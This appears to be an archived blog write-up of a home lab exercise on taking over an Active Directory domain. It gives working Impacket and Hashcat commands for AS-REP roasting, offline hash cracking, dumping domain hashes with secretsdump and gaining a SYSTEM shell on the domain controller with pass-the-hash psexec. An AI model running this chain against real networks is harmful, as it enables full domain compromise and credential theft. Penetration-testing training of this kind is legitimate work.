# Complete Active Directory Takeover via AS-REP Roasting and Psexec (Scenario 2)

- **Source URL:** https://medium.com/@aminouji23/complete-active-directory-takeover-via-as-rep-roasting-and-psexec-scenario-2-a4cc1e7454e0?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250821181415/https://medium.com/@aminouji23/complete-active-directory-takeover-via-as-rep-roasting-and-psexec-scenario-2-a4cc1e7454e0
- **Fetched:** 2026-12-20
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10215 (id 10215)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# **Complete Active Directory Takeover via AS-REP Roasting and Psexec (Scenario 2)**

2 min readJul 14, 2025

# 🔎 Lab Overview

- **Domain**: GREEN.LOCAL
- **Attacker machine**: Kali Linux
- **Target**: Windows Server (DC1)
- **Initial access**: Valid domain user creds (`hacker:Passw0rd0`)

# 🔥 Attack Path Summary

1. Recon valid users
2. AS-REP Roasting on user4
3. Crack the AS-REP hash with Hashcat
4. Dump domain hashes with secretsdump.py
5. Use psexec.py with Administrator NT hash for full SYSTEM shell on DC1

# 🔹 Step-by-Step Walkthrough

# ✅ Step 1: Initial Recon and AS-REP Roasting

```
# users.txt contains valid usernames
PYTHONPATH=.. python3 GetNPUsers.py green.local/ -no-pass -usersfile users.txt -dc-ip 192.168.1.40
```
**Result:** Only `user4` had `UF_DONT_REQUIRE_PREAUTH` set.

`$krb5asrep$23$user4@GREEN.LOCAL:<HASH>`
# ⚖️ Step 2: Cracking the Hash

`hashcat -m 18200 asrep_hash.txt /usr/share/wordlists/rockyou.txt`
**Result:** `user4:Passw0rd4`

# 🔐 Step 3: Dumping Domain Hashes

`PYTHONPATH=.. python3 secretsdump.py green.local/user4:'Passw0rd4'@192.168.1.40`
**Output included:**

- NTLM hashes for all users
- `krbtgt` hash (for Golden Ticket)
- `Administrator` NT hash: `f533c601d800c9941a817daf1ea67ade`

# ⚖️ Step 4: Full Compromise with psexec.py

```
PYTHONPATH=.. python3 psexec.py GREEN.LOCAL/Administrator@192.168.1.40 \
  -hashes aad3b435b51404eeaad3b435b51404ee:f533c601d800c9941a817daf1ea67ade
```
**Result:**

```
C:\Windows\system32> hostname
DC1
```
```
C:\Windows\system32> whoami
nt authority\system
```
🚀 **Full SYSTEM access on the Domain Controller!**

# 🚪 Tools Used

- Impacket (GetNPUsers, secretsdump, psexec)
- Hashcat (mode 18200)
- Rockyou wordlist

# 🌐 Medium & LinkedIn Sharing Plan

*This is Scenario #2 after our first AD lab write-up. Check it here: Scenario 1 Write-up 🔗*


Stay tuned for the **video demo** of this scenario on LinkedIn!

# 📉 Summary

This attack shows how a single misconfigured user (`user4`) with no pre-auth can lead to full **domain compromise** using:

- AS-REP Roasting
- Hash cracking
- NTDS hash dump
- Admin psexec access

vd tutorial in LinkedIn: [Link](/@aminouji23/complete-active-directory-takeover-via-as-rep-roasting-and-psexec-scenario-2-a4cc1e7454e0)
